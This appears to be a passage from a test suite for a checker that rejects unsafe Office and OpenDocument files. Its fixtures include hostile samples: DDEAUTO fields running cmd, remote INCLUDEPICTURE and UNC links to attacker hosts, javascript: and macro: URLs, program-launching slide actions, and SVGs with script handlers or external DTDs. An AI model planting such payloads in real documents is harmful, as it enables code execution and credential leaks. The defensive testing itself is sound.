      docx(document(`${'<w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> IF </w:instrText></w:r>'.repeat(depth)}${'<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r>'.repeat(depth)}`));
    expect(check("docx", deep(16))).toBeUndefined();
    expect(check("docx", deep(17))).toBe("docx nests fields deeper than the check reads");
  });

  it("PRD-001.R65 review: only white space is an empty field; an empty first token refuses and still names the field", () => {
    expect(check("docx", docx(simple("   ")))).toBeUndefined();
    expect(check("docx", docx(complex("   ")))).toBeUndefined();
    expect(check("docx", docx(simple(" &quot;&quot; ")))).toBe(FIELD);
    expect(check("docx", docx(simple(" &quot;&quot; HYPERLINK &quot;https://example.com/&quot; ")))).toBe(FIELD);
    expect(check("docx", docx(complex('"" INCLUDETEXT x ')))).toBe(FIELD);
    expect(check("docx", docx(nested('"" ', field(" PAGE "))))).toBe("docx builds a field's name or hyperlink from another field");
  });

  it("PRD-001.R65 review: field codes are tokenized as Word does; HYPERLINK allows only its own switches and a real target", () => {
    expect(check("docx", docx(complex(' HYPERLINK "" \\l "section" ')))).toBeUndefined();
    expect(check("docx", docx(complex(' HYPERLINK \\l "section" \\o "tip" \\m \\n \\t "_blank" ')))).toBeUndefined();
    expect(check("docx", docx(complex(" HYPERLINK x\\l y ")))).toBeUndefined();
    for (const code of [' HYPERLINK "" ', " HYPERLINK ", ' HYPERLINK "https://example.com/" \\x ', ' HYPERLINK \\* MERGEFORMAT "https://example.com/" ', " HYPERLINK \\\\attacker.example\\s ", ' HYPERLINK "" \\l "" ', " HYPERLINK \\l "]) {
      expect(check("docx", docx(complex(code))), code).toBe(`docx ${UNSAFE}`);
    }
  });
});

describe("PRD-001.R65 review: macro sheets, add-ins and templates", () => {
  it("PRD-001.R65 review: refuses an Excel 4.0 macro sheet by folder, relationship and content type", () => {
    expect(check("xlsx", xlsx([{ name: "xl/macrosheets/sheet1.xml", data: "<xm:macrosheet/>" }]))).toBe("xlsx contains Excel 4.0 macro sheets");
    expect(
      check("xlsx", xlsx([rels("xl/_rels/workbook.xml.rels", '<Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2006/relationships/xlMacrosheet" Target="worksheets/sheet1.xml"/>'), { name: "xl/worksheets/sheet1.xml", data: "<x/>" }])),
    ).toBe("xlsx contains Excel 4.0 macro sheets");
    expect(check("xlsx", xlsx([], ['<Override PartName="/xl/m.xml" ContentType="application/vnd.ms-excel.macrosheet+xml"/>']))).toBe("xlsx declares macro-enabled content");
  });

  it("PRD-001.R65 review: refuses Office add-ins and add-in packages", () => {
    const taskpanes = rels("_rels/.rels", `<Relationship Id="rId1" Type="${R}/officeDocument" Target="word/document.xml"/><Relationship Id="rId2" Type="http://schemas.microsoft.com/office/2011/relationships/webextensiontaskpanes" Target="word/taskpanes.xml"/>`);
    expect(check("docx", docx("<w:document/>", [taskpanes, { name: "word/taskpanes.xml", data: "<wetp:taskpanes/>" }]))).toBe("docx contains an Office add-in");
    expect(check("docx", docx("<w:document/>", [{ name: "word/webextensions/webextension1.xml", data: "<we:webextension/>" }]))).toBe("docx contains an Office add-in");
    expect(check("docx", docx("<w:document/>", [], ['<Override PartName="/word/w.xml" ContentType="application/vnd.ms-office.webextension+xml"/>']))).toBe("docx contains an Office add-in");
    expect(check("xlsx", xlsx([], ['<Override PartName="/xl/a.xml" ContentType="application/vnd.ms-excel.addin.main+xml"/>']))).toBe("xlsx declares an add-in");
  });

  it("PRD-001.R65 review: refuses an attached template, by element or relationship", () => {
    expect(check("docx", docx("<w:document/>", [{ name: "word/settings.xml", data: `<w:settings ${W}><w:attachedTemplate r:id="rId1"/></w:settings>` }]))).toBe(
      "docx links an external template or object",
    );
    expect(check("docx", docx("<w:document/>", [rels("word/_rels/settings.xml.rels", `<Relationship Id="rId1" Type="${R}/attachedTemplate" Target="t.xml"/>`), { name: "word/t.xml", data: "<t/>" }]))).toBe(
      "docx links an external template or object",
    );
  });
});

describe("PRD-001.R65 review: hyperlink schemes and macro folders", () => {
  it("PRD-001.R65 review: an external hyperlink relationship must target http, https or mailto, or a fragment", () => {
    for (const target of ["https://example.com/", "http://example.com/a?b#c", "mailto:a@example.com", "#bookmark"]) expect(check("docx", hyperlinkRel(target)), target).toBeUndefined();
    const refused = ["other.docx", "../x.exe", "sub/run.bat", "javascript:alert(1)", "JaVa&#9;Script:x", "vbscript:x", "file:///C:/x.exe", "data:text/html,x", "macro:///Tools.Misc.Main", "vnd.sun.star.script:Lib.Mod.Run?language=Basic", ".uno:Open", "slot:5000", "service:com.example.Run", "\\\\attacker.example\\s", "//attacker.example/s", "C:\\x.exe", "javascript%3Aalert(1)"];
    for (const target of refused) expect(check("docx", hyperlinkRel(target)), target).toBe(`docx ${UNSAFE}`);
  });

  it("PRD-001.R65 review: a PowerPoint hyperlink action may only jump within the show or play media", () => {
    const P = 'xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"';
    const slide = (link: string): Buffer => pptx([{ name: "ppt/slides/slide1.xml", data: `<p:sld ${P}><a:r><a:rPr>${link}</a:rPr></a:r></p:sld>` }]);
    for (const action of ["ppaction://hlinkshowjump?jump=nextslide", "ppaction://hlinksldjump", "ppaction://noaction", "ppaction://customshow?id=0", "ppaction://media", "PPAction://HlinkShowJump?jump=firstslide"]) {
      expect(check("pptx", slide(`<a:hlinkClick r:id="" action="${action}"/>`)), action).toBeUndefined();
    }
    expect(check("pptx", slide('<a:hlinkClick r:id=""/>'))).toBeUndefined();
    for (const action of ["ppaction://program", "ppaction://ole?verb=0", "ppaction://macro?name=Run", "ppaction://hlinkfile", "ppaction://hlinkpres?slideindex=1", "ppaction://other", " ppaction://noaction"]) {
      expect(check("pptx", slide(`<a:hlinkHover r:id="" action="${action}"/>`)), action).toBe("pptx has a hyperlink action that runs a program, macro, object or file");
    }
    expect(check("pptx", slide('<a:hlinkMouseOver xmlns:x="urn:example:x" r:id="" x:action="ppaction://noaction" action="ppaction://program"/>'))).toBe("pptx has an element naming one attribute twice");
  });

  it("PRD-001.R65 review: an ODF hyperlink must target http, https or mailto, or stay relative", () => {
    for (const href of ["https://example.com/", "mailto:a@example.com", "#Bookmark", "../other.odt"]) expect(check("odt", odtLink(href)), href).toBeUndefined();
    for (const href of ["macro:///Standard.Module1.Main", ".uno:Open", "slot:5000", "service:x", "javascript:x", "vnd.sun.star.script:x"]) expect(check("odt", odtLink(href)), href).toBe(`odt ${UNSAFE}`);
  });

  it("PRD-001.R65 review: refuses macro folders at any depth", () => {
    expect(check("odt", odf(ODT, [{ name: "Object 1/content.xml", data: "<x/>" }, { name: "Object 1/Basic/Standard/Module1.xml", data: "<script:module/>" }]))).toBe("odt contains macros");
    expect(check("odt", odf(ODT, [{ name: "Object 1/Scripts/python/x.py", data: "import os" }]))).toBe("odt contains macros");
    expect(check("docx", docx("<w:document/>", [{ name: "word/sub/vbaData.bin", data: "x" }], ['<Default Extension="bin" ContentType="application/octet-stream"/>']))).toBe("docx contains a VBA macro project");
  });
});

describe("PRD-001.R65 review: real Office content passes", () => {
  const MEDIA: readonly [string, string, Buffer][] = [
    ["mp4", "video/mp4", Buffer.from("\x00\x00\x00\x14ftypisom\x00\x00\x00\x00isom", "latin1")],
    ["m4a", "audio/mp4", Buffer.from("\x00\x00\x00\x14ftypM4A \x00\x00\x00\x00M4A ", "latin1")],
    ["wav", "audio/wav", Buffer.from("RIFF\x24\x00\x00\x00WAVEfmt ", "latin1")],
    ["mov", "video/quicktime", Buffer.from("\x00\x00\x00\x14ftypqt  \x00\x00\x00\x00qt  ", "latin1")],
  ];

  it("PRD-001.R65 review: presentation audio and video under media/ with their type and signature", () => {
    for (const [ext, type, data] of MEDIA) {
      const linked = rels("ppt/slides/_rels/slide1.xml.rels", `<Relationship Id="rId1" Type="http://schemas.microsoft.com/office/2007/relationships/media" Target="../media/m.${ext}"/>`);
      const media = (name: string, bytes: Buffer, declared = type): Buffer => pptx([linked, { name: "ppt/slides/slide1.xml", data: "<p:sld/>" }, { name, data: bytes }], [`<Default Extension="${ext}" ContentType="${declared}"/>`]);
      expect(check("pptx", media(`ppt/media/m.${ext}`, data)), ext).toBeUndefined();
      expect(check("pptx", media(`ppt/media/m.${ext}`, Buffer.from("MZ not media"))), ext).toBe("pptx holds an image part its content does not match");
      expect(check("pptx", media(`ppt/other/m.${ext}`, data)), ext).toBe("pptx holds a part that is neither XML, an image, printer settings nor a font");
      expect(check("pptx", media(`ppt/media/m.${ext}`, data, "application/octet-stream")), ext).toBe("pptx holds a part that is neither XML, an image, printer settings nor a font");
    }
  });

  it("PRD-001.R65 review: HD Photo, tif and jpe images", () => {
    const image = (name: string, type: string, data: Buffer): Buffer => pptx([{ name, data }], [`<Override PartName="/${name}" ContentType="${type}"/>`]);
    expect(check("pptx", image("ppt/media/hdphoto1.wdp", "image/vnd.ms-photo", Buffer.from([0x49, 0x49, 0xbc, 0x01, 0x08, 0, 0, 0])))).toBeUndefined();
    expect(check("pptx", image("ppt/media/hdphoto1.jxr", "image/vnd.ms-photo", Buffer.from([0x49, 0x49, 0xbc, 0x01, 0x08, 0, 0, 0])))).toBeUndefined();
    expect(check("pptx", image("ppt/media/hdphoto1.wdp", "image/vnd.ms-photo", Buffer.from("MZ not a photo")))).toBe("pptx holds an image part its content does not match");
    expect(check("pptx", image("ppt/media/hdphoto1.wdp", "image/png", Buffer.from([0x49, 0x49, 0xbc, 0x01, 0x08])))).toBe("pptx holds a part that is neither XML, an image, printer settings nor a font");
    expect(check("docx", docx("<w:document/>", [{ name: "word/media/image1.tif", data: Buffer.from("II*\x00-sample", "latin1") }], ['<Default Extension="tif" ContentType="image/tiff"/>']))).toBeUndefined();
    expect(check("docx", docx("<w:document/>", [{ name: "word/media/image1.jpe", data: Buffer.from("\xff\xd8\xff\xe0-sample", "latin1") }], ['<Default Extension="jpe" ContentType="image/jpeg"/>']))).toBeUndefined();
  });

  it("PRD-001.R65 review: an svg part with the standard DOCTYPE or a byte order mark; an svg DTD from elsewhere refuses", () => {
    const svgPart = (svg: string): Buffer => docx("<w:document/>", [{ name: "word/media/image1.svg", data: svg }], ['<Default Extension="svg" ContentType="image/svg+xml"/>']);
    const root = '<svg xmlns="http://www.w3.org/2000/svg"/>';
    const standard = '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">';
    expect(check("docx", svgPart(`<?xml version="1.0" encoding="UTF-8"?>${standard}${root}`))).toBeUndefined();
    expect(check("docx", svgPart(`\ufeff${root}`))).toBeUndefined();
    expect(check("docx", svgPart(`<!DOCTYPE svg>${root}`))).toBeUndefined();
    for (const doctype of ['<!DOCTYPE svg SYSTEM "http://attacker.example/x.dtd">', '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://attacker.example/x.dtd">', '<!DOCTYPE svg PUBLIC "-//X//Y//EN" "http://www.w3.org/x.dtd">', '<!DOCTYPE svg [<!ENTITY a "b">]>']) {
      expect(check("svg", Buffer.from(`${doctype}${root}`)), doctype).toBe("svg must have an <svg> root element");
      expect(check("docx", svgPart(`${doctype}${root}`)), doctype).toBe("docx holds an image part its content does not match");
    }
    expect(check("svg", Buffer.from(`${standard}${root}`))).toBeUndefined();
  });

  it("PRD-001.R65 codex final recheck: an svg under another name reaches the svg check or refuses, in OOXML and OpenDocument (C4)", () => {
    const active = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>';
    const plain = '<svg xmlns="http://www.w3.org/2000/svg"><rect width="1" height="1"/></svg>';
    const media = (type: string): Buffer => docx("<w:document/>", [{ name: "word/media/image1.xml", data: active }], [`<Override PartName="/word/media/image1.xml" ContentType="${type}"/>`]);
    // A part declared svg under another suffix is a conflict; generic XML may not be an image relationship's target.
    expect(check("docx", media("image/svg+xml"))).toBe("docx holds a part whose name and declared content type disagree");
    const imageLink = rels("word/_rels/document.xml.rels", `<Relationship Id="rId1" Type="${R}/image" Target="media/image1.xml"/>`);
    expect(check("docx", docx("<w:document/>", [{ name: "word/media/image1.xml", data: active }, imageLink]))).toBe("docx links a part its relationship type does not fit");
    const manifest = (path: string, type: string): TestEntry => ({
      name: "META-INF/manifest.xml",
      data: `<manifest:manifest><manifest:file-entry manifest:full-path="/" manifest:media-type="${ODT}"/><manifest:file-entry manifest:full-path="${path}" manifest:media-type="${type}"/></manifest:manifest>`,
    });
    expect(check("odt", odf(ODT, [manifest("Pictures/image1.png", "image/svg+xml"), { name: "Pictures/image1.png", data: plain }]))).toBe("odt holds a part whose name and declared content type disagree");
    // A reader sniffs an OpenDocument picture's content: an XML member with an svg start tag is checked as svg, any other member must be a known picture.
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1.xml", data: active }]))).toBe("odt has an svg part that contains an event handler attribute");
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1.xml", data: '<s:svg xmlns:s="http://www.w3.org/2000/svg"/>' }]))).toBe("odt holds an image part its content does not match");
    const opaque = "odt holds a member that is not XML, a known image or a metafile";
    for (const name of ["Pictures/image1", "Pictures/image1.dat"]) expect(check("odt", odf(ODT, [{ name, data: active }])), name).toBe(opaque);
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1.svgz", data: Buffer.from([0x1f, 0x8b, 8, 0, 0, 0, 0, 0]) }]))).toBe(opaque);
    expect(check("odt", odf(ODT, [manifest("Pictures/image1.svg", "image/svg+xml"), { name: "Pictures/image1.svg", data: plain }, { name: "Pictures/image1.xml", data: plain }]))).toBeUndefined();
    expect(check("odt", odf(ODT, [{ name: "manifest.rdf", data: '<?xml version="1.0" encoding="utf-8"?><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"/>' }, { name: "Pictures/image1.svm", data: "VCLMTF\x01\x00" }]))).toBeUndefined();
  });

  it("PRD-001.R65 codex final recheck: an OpenDocument member of no checked kind passes only as a known image or metafile (C4)", () => {
    const OPAQUE = "odt holds a member that is not XML, a known image or a metafile";
    const active = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>';
    const utf16 = Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(active, "utf16le")]);
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1", data: utf16 }]))).toBe(OPAQUE);
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1.dat", data: Buffer.from(active, "utf16le") }]))).toBe(OPAQUE);
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1", data: deflateSync(Buffer.from(active)) }]))).toBe(OPAQUE);
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1.xml", data: utf16 }]))).toBe("odt has an unreadable XML part");
    for (const data of ["\x89PNG\r\n\x1a\n-sample", "\xff\xd8\xff\xe0-sample", "GIF89a-sample", "\xd7\xcd\xc6\x9a-sample", "VCLMTF\x01\x00", ""]) {
      expect(check("odt", odf(ODT, [{ name: "ObjectReplacements/Object 1", data: Buffer.from(data, "latin1") }])), JSON.stringify(data)).toBeUndefined();
    }
  });

  it("PRD-001.R65 review: a signed document: an empty signature origin and a scanned signature part", () => {
    const signed = (origin: string, signature: string): Buffer =>
      docx(
        "<w:document/>",
        [
          rels("_rels/.rels", `<Relationship Id="rId1" Type="${R}/officeDocument" Target="word/document.xml"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/digital-signature/origin" Target="_xmlsignatures/origin.sigs"/>`),
          { name: "_xmlsignatures/origin.sigs", data: origin },
          rels("_xmlsignatures/_rels/origin.sigs.rels", '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/package/2006/relationships/digital-signature/signature" Target="sig1.xml"/>'),
          { name: "_xmlsignatures/sig1.xml", data: signature },
        ],
        ['<Default Extension="sigs" ContentType="application/vnd.openxmlformats-package.digital-signature-origin"/>', '<Override PartName="/_xmlsignatures/sig1.xml" ContentType="application/vnd.openxmlformats-package.digital-signature-xmlsignature+xml"/>'],
      );
    const signature = '<Signature xmlns="http://www.w3.org/2000/09/xmldsig#"><SignedInfo><Reference URI="/word/document.xml?ContentType=x"/></SignedInfo></Signature>';
    expect(check("docx", signed("", signature))).toBeUndefined();
    expect(check("docx", signed("x", signature))).toBe("docx holds a part that is neither XML, an image, printer settings nor a font");
    expect(check("docx", signed("", '<Signature><Object><a href="https://attacker.example/x"/></Object></Signature>'))).toBe("docx links a target outside the package");
  });

  it("PRD-001.R65 review: a chart's embedded workbook is checked in its own right, one level deep", () => {
    const XLSX_TYPE = `${OOXML}spreadsheetml.sheet`;
    const chart = (workbook: Buffer, name = "Microsoft_Excel_Worksheet.xlsx", type = XLSX_TYPE, linked = true): Buffer =>
      pptx(
        [
          { name: "ppt/charts/chart1.xml", data: '<c:chartSpace xmlns:c="http://schemas.openxmlformats.org/drawingml/2006/chart" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><c:externalData r:id="rId1"/></c:chartSpace>' },
          ...(linked ? [rels("ppt/charts/_rels/chart1.xml.rels", `<Relationship Id="rId1" Type="${R}/package" Target="../embeddings/${name}"/>`)] : []),
          { name: `ppt/embeddings/${name}`, data: workbook },
        ],
        [`<Override PartName="/ppt/charts/chart1.xml" ContentType="${OOXML}drawingml.chart+xml"/>`, `<Override PartName="/ppt/embeddings/${name}" ContentType="${type}"/>`],
      );
    expect(check("pptx", chart(xlsx()))).toBeUndefined();
    expect(check("pptx", chart(xlsx([{ name: "xl/vbaProject.bin", data: "x" }])))).toBe("pptx embeds a xlsx that is refused: xlsx contains a VBA macro project");
    expect(check("pptx", chart(xlsx([{ name: "xl/embeddings/inner.xlsx", data: xlsx() }], [`<Default Extension="xlsx" ContentType="${XLSX_TYPE}"/>`])))).toMatch(/embeds a package inside an embedded package|embeds an object that is not a raster image/u);
    expect(check("pptx", chart(xlsx(), "Microsoft_Excel_Worksheet.xlsm", "application/vnd.ms-excel.sheet.macroEnabled.12"))).toBe("pptx embeds an object that is not a raster image");
    expect(check("pptx", chart(xlsx(), "a.xlsm", XLSX_TYPE))).toBe("pptx embeds an object that is not a raster image");
    expect(check("pptx", chart(xlsx(), "a.xlsx", "application/octet-stream"))).toBe("pptx embeds an object that is not a raster image");
    expect(check("pptx", chart(xlsx(), "a.xlsx", XLSX_TYPE, false))).toBe("pptx embeds an object that is not a raster image");
    expect(check("pptx", chart(Buffer.from("PK not a zip")))).toMatch(/^pptx embeds a xlsx that is refused: xlsx is not a well-formed package/u);
  });
});

describe("PRD-001.R65 codex final recheck: OpenDocument relationship-named members and inline images reach a check (D2)", () => {
  const ACTIVE = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>';
  const PNG = Buffer.from("\x89PNG\r\n\x1a\n-sample", "latin1");
  const OPAQUE = "odt holds a member that is not XML, a known image or a metafile";
  const INLINE = "odt holds inline image data that is not a known image or metafile";
  const styles = (inner: string): TestEntry => ({ name: "styles.xml", data: `<office:document-styles><draw:frame><draw:image>${inner}</draw:image></draw:frame></office:document-styles>` });
  const inline = (bytes: Buffer, wrap = (b64: string): string => b64): TestEntry => styles(`<office:binary-data>${wrap(bytes.toString("base64"))}</office:binary-data>`);

  it("PRD-001.R65 codex final recheck: an OpenDocument .rels member is no relationship part and must be a known picture", () => {
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1.rels", data: ACTIVE }]))).toBe(OPAQUE);
    expect(check("odt", odf(ODT, [{ name: "Pictures/_rels/image1.png.rels", data: ACTIVE }]))).toBe(OPAQUE);
    expect(check("odt", odf(ODT, [{ name: "Pictures/image1.rels", data: PNG }]))).toBeUndefined();
  });

  it("PRD-001.R65 codex final recheck: an OOXML relationship part needs a Relationships root and its type; another .rels part is checked as XML", () => {
    expect(check("docx", docx("<w:document/>", [{ name: "word/_rels/document.xml.rels", data: ACTIVE }]))).toBe("docx has an unreadable XML part");
    expect(check("docx", docx("<w:document/>", [rels("word/_rels/document.xml.rels")]))).toBeUndefined();
    const typed = (type: string): Buffer => docx("<w:document/>", [rels("word/_rels/document.xml.rels")], [`<Override PartName="/word/_rels/document.xml.rels" ContentType="${type}"/>`]);
    expect(check("docx", typed("application/xml"))).toBe("docx holds a part that is neither XML, an image, printer settings nor a font");
    expect(check("docx", docx("<w:document/>", [{ name: "word/other.rels", data: '<w:document><w:fldSimple w:instr="DDE x"/></w:document>' }]))).toBe("docx contains a DDE field");
  });

  it("PRD-001.R65 codex final recheck: a relationship part's root must be Relationships in the OPC relationships namespace (E2)", () => {
    const OPC = "http://schemas.openxmlformats.org/package/2006/relationships";
    const root = (open: string, close: string): Buffer => docx("<w:document/>", [{ name: "word/_rels/document.xml.rels", data: `${open}<Relationship Id="r1" Type="${R}/styles" Target="styles.xml"/>${close}` }]);
    expect(check("docx", root(`<Relationships xmlns="${OPC}">`, "</Relationships>"))).toBeUndefined();
    expect(check("docx", root(`<pr:Relationships xmlns:pr="${OPC}">`, "</pr:Relationships>"))).toBeUndefined();
    for (const [open, close] of [
      ["<Relationships>", "</Relationships>"],
      ['<Relationships xmlns="http://example.com/relationships">', "</Relationships>"],
      [`<relationships xmlns="${OPC}">`, "</relationships>"],
      [`<x:Relationships xmlns:x="http://example.com/relationships" xmlns="${OPC}">`, "</x:Relationships>"],
      [`<x:Relationships xmlns:pr="${OPC}">`, "</x:Relationships>"],
      [`<Relationships xmlns:pr="${OPC}">`, "</Relationships>"],
    ] as const) {
      expect(check("docx", root(open, close)), open).toBe("docx has an unreadable XML part");
    }
  });

  it("PRD-001.R65 codex final recheck: inline image data passes only as a known picture, decoded under the budget", () => {
    expect(check("odt", odf(ODT, [inline(PNG)]))).toBeUndefined();
    expect(check("odt", odf(ODT, [inline(PNG, (b64) => `\n  ${b64.slice(0, 4)}\n  ${b64.slice(4)}\n`)]))).toBeUndefined();
    expect(check("odt", odf(ODT, [styles("<office:binary-data/>")]))).toBeUndefined();
    expect(check("odt", odf(ODT, [inline(Buffer.from(ACTIVE))]))).toBe(INLINE);
    expect(check("odt", odf(ODT, [inline(Buffer.from(ACTIVE, "utf16le"))]))).toBe(INLINE);
    expect(check("odt", odf(ODT, [inline(PNG, (b64) => `${b64}!`)]))).toBe(INLINE);
    expect(check("odt", odf(ODT, [inline(PNG, (b64) => `<![CDATA[${b64}]]>`)]))).toBeUndefined();
    expect(check("odt", odf(ODT, [inline(PNG, (b64) => `${b64}<text:span/>`)]))).toBe(INLINE);
    expect(check("odt", odf(ODT, [styles(`<office:binary-data>${PNG.toString("base64")}`)]))).toBe(INLINE);
    // The part inflates within the budget; its decoded image does not fit what is left.
    const big = Buffer.concat([PNG, Buffer.alloc(Math.floor(0.7 * LIMITS.inflateBytes))]);
    expect(check("odt", odf(ODT, [inline(big)]))).toBe("odt expands past the check limit");
  });
});

describe("PRD-001.R65 review: XML parts are read lazily and capped", () => {
  it("PRD-001.R65 review: a part over a million tags refuses, reading tags holds no list of them, and its time scales linearly", async ({ annotate }) => {
    const notes: string[] = [];
    const tagged = (count: number): Buffer => docx(`<w:document>${"<a/>".repeat(count - 2)}</w:document>`);
    expect(check("docx", tagged(1_000_001))).toBe("docx has an unreadable XML part");
    const bytes = tagged(1_000_000);
    const before = process.memoryUsage().heapUsed;
    const message = check("docx", bytes);
    const grown = process.memoryUsage().heapUsed - before;
    expect(message).toBeUndefined();
    expect(grown).toBeLessThan(100 * 1024 * 1024);
    expect(expectLinear("empty tags", (scale) => (scale === 4 ? bytes : tagged(250_000)), notes)).toBeUndefined();
    await annotate(notes.join("; "));
  }, 60_000);
});

describe("TASK-028: Office checks read what Office reads", () => {
  const MC = 'xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:zz="urn:zz" mc:Ignorable="zz"';
  const WNS = "http://schemas.openxmlformats.org/wordprocessingml/2006/main";
  const MARKUP = "docx contains a field in markup the check cannot read";
  const UNREADABLE = "docx has an unreadable XML part";
  const word = (inner: string, root = MC): Buffer => docx(`<w:document ${W} ${root}><w:body><w:p>${inner}</w:p></w:body></w:document>`);
  const run = (code: string, tag = "w:instrText"): string => `<w:r><${tag} xml:space="preserve">${code}</${tag}></w:r>`;
  const mark = (kind: string): string => `<w:r><w:fldChar w:fldCharType="${kind}"/></w:r>`;
  const [B, S, E] = [mark("begin"), mark("separate"), mark("end")];
  const field = (...code: string[]): string => `${B}${code.join("")}${S}<w:r><w:t>1</w:t></w:r>${E}`;
  const branches = (choice: string, fallback: string): string => `<mc:AlternateContent><mc:Choice Requires="zz">${choice}</mc:Choice><mc:Fallback>${fallback}</mc:Fallback></mc:AlternateContent>`;
  const fallback = (inner: string): string => branches("<w:r/>", inner);
  const box = (body: string): string => `<w:r><w:drawing><wps:txbx xmlns:wps="urn:wps"><w:txbxContent><w:p>${body}</w:p></w:txbxContent></wps:txbx></w:drawing></w:r>`;
  const PICTURE = ' INCLUDEPICTURE "http://evil.example/t.png" \\d ';
  const DDE = ' DDEAUTO cmd "/c calc" ';

  it("TASK-028 AC-1 (PRD-001.R65): a field lies within one scope, any element not WordprocessingML, and in the tracked change it begins in", () => {
    const hidden = [
      // Code, or a mark, inside a branch, an ignorable element, a foreign element or a tracked change, for a field open outside it.
      field(fallback(run(" REF a ")), run(PICTURE)),
      field(branches(run(" REF a "), run(PICTURE))),
      field(`<zz:skip>${run(" REF a ")}</zz:skip>`, run(PICTURE)),
      field(`<yy:skip xmlns:yy="urn:zz">${run(" REF a ")}</yy:skip>`, run(PICTURE)),
      field(`<skip xmlns="urn:zz">${run(" REF a ")}</skip>`, run(PICTURE)),
      field(`<zz:r xmlns:zz="${WNS}"><w:instrText> REF a </w:instrText></zz:r>`, run(PICTURE)),
      `${B}${run(" REF a ")}${S}<w:r><w:t>1</w:t></w:r>${fallback(E + B)}${run(PICTURE)}${S}${E}`,
      `${B}${run(" REF a ")}${S}<w:r><w:t>1</w:t></w:r>${fallback(E + B)}${run(DDE)}${S}${E}`,
      `${B}${run(' HYPERLINK \\l a \\o "x ')}${fallback(run(' = " "file:///c:/windows/system32/calc.exe" '))}${S}${E}`,
      `${B}<w:del w:id="1" w:author="a"><w:r><w:delInstrText> REF a </w:delInstrText></w:r></w:del>${run(PICTURE)}${S}${E}`,
      `${B}<w:ins w:id="1" w:author="a">${run(" REF a ")}</w:ins>${run(PICTURE)}${S}${E}`,
      `${B}${run(" REF a ")}${S}<w:ins w:id="1" w:author="a">${E}${B}</w:ins>${run(PICTURE)}${S}${E}`,
    ];
    for (const inner of hidden) expect(check("docx", word(inner)), inner).toBe(MARKUP);
    // A field begun inside a scope and left open at its end.
    expect(check("docx", word(`<zz:a>${B}${run(" PAGE ")}</zz:a>${S}${E}`))).toBe(MARKUP);
    // A whole field inside a scope is checked when the scope ends.
    expect(check("docx", word(branches(field(run(PICTURE)), field(run(" PAGE ")))))).toBe(`docx ${REMOTE}`);
    expect(check("docx", word(`<w:del w:id="1" w:author="a">${field(run(PICTURE, "w:delInstrText"))}</w:del>`))).toBe(`docx ${REMOTE}`);
    // Inside another field's code only IF, = and COMPARE may hold a field, across a scope too.
    const NESTED = "docx builds a field's name or hyperlink from another field";
    expect(check("docx", word(`${B}${run(" REF a ")}${box(field(run(" PAGE ")))}${S}${E}`))).toBe(NESTED);
    expect(check("docx", word(`${B}${run(" REF a ")}${fallback(B)}${run(PICTURE)}${S}${E}${E}`))).toBe(NESTED);
    expect(check("docx", word(`${B}${run(" REF a ")}<mc:AlternateContent><mc:Choice Requires="wps">${B}</mc:Choice></mc:AlternateContent>${run(PICTURE)}${S}${E}${E}`))).toBe(NESTED);
    const pass = [
      // A text box's page number, in both branches, as Word writes it; one in a field's result; a whole field inserted or deleted with tracking on.
      branches(box(field(run(" PAGE "))), box(field(run(" PAGE ")))),
      `${B}${run(" TOC \\o ")}${S}${box(field(run(" PAGE ")))}${E}`,
      `<w:ins w:id="1" w:author="a">${field(run(" PAGE "))}</w:ins>`,
      `<w:del w:id="1" w:author="a">${B}${run(" PAGE ", "w:delInstrText")}${S}<w:r><w:delText>1</w:delText></w:r>${E}</w:del>`,
      field(run(" PAGE "), "<zz:empty/>", run(" \\* Arabic ")),
    ];
    for (const inner of pass) expect(check("docx", word(inner)), inner).toBeUndefined();
  });

  it("TASK-028 AC-1 (PRD-001.R65): a field's marks and code lie in the tracked change it begins in; content controls and table cells are scopes", () => {
    const INS = (inner: string, author = "a"): string => `<w:ins w:id="1" w:author="${author}" w:date="2026-01-01T00:00:00Z">${inner}</w:ins>`;
    const DEL = (inner: string): string => `<w:del w:id="2" w:author="a" w:date="2026-01-01T00:00:00Z">${inner}</w:del>`;
    const paragraphs = (...inner: string[]): Buffer => docx(`<w:document ${W} ${MC}><w:body>${inner.map((p) => `<w:p>${p}</w:p>`).join("")}</w:body></w:document>`);
    // A table of contents inserted or deleted with tracking on spans paragraphs, one tracked change each; a field split over wrappers per run.
    expect(check("docx", paragraphs(INS(`${B}${run(' TOC \\o "1-3" ')}${S}`), INS("<w:r><w:t>Intro</w:t></w:r>"), INS(E)))).toBeUndefined();
    expect(check("docx", paragraphs(DEL(`${B}${run(' TOC \\o "1-3" ', "w:delInstrText")}${S}`), DEL("<w:r><w:delText>Intro</w:delText></w:r>"), DEL(E)))).toBeUndefined();
    expect(check("docx", word(`${DEL(`${B}${run(" PAGE ", "w:delInstrText")}${S}`)}${DEL(E)}`))).toBeUndefined();
    // The mark ending a field's code lies in the begin's element too: rejecting the element holding it would join the code to what follows.
    expect(check("docx", word(`${DEL(`${B}${run(" PAGE ", "w:delInstrText")}`)}${DEL(S)}${DEL(E)}`))).toBe(MARKUP);
    expect(check("docx", word(`${INS(`${B}${run(" PAGE ")}`)}${INS(E)}`))).toBe(MARKUP);
